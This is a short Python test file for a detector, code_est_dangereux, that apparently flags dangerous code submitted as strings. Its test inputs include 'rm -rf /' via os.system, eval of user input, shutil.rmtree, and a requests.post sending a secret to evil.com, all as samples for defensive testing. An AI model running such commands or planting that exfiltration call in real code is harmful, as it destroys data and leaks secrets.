from security.code_filter import code_est_dangereux
import sys
import os
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))


def test_code_sur_detecte_comme_sur():
    code_ok = "def addition(a, b):\n    return a + b"
    assert code_est_dangereux(code_ok) == False


def test_os_system_detecte_dangereux():
    code_danger = "import os\nos.system('rm -rf /')"
    assert code_est_dangereux(code_danger) == True


def test_eval_detecte_dangereux():
    code_danger = "eval(user_input)"
    assert code_est_dangereux(code_danger) == True


def test_shutil_rmtree_detecte_dangereux():
    code_danger = "import shutil\nshutil.rmtree('/dossier')"
    assert code_est_dangereux(code_danger) == True


def test_import_requests_detecte_dangereux():
    code_danger = "import requests\nrequests.post('http://evil.com', data=secret)"
    assert code_est_dangereux(code_danger) == True
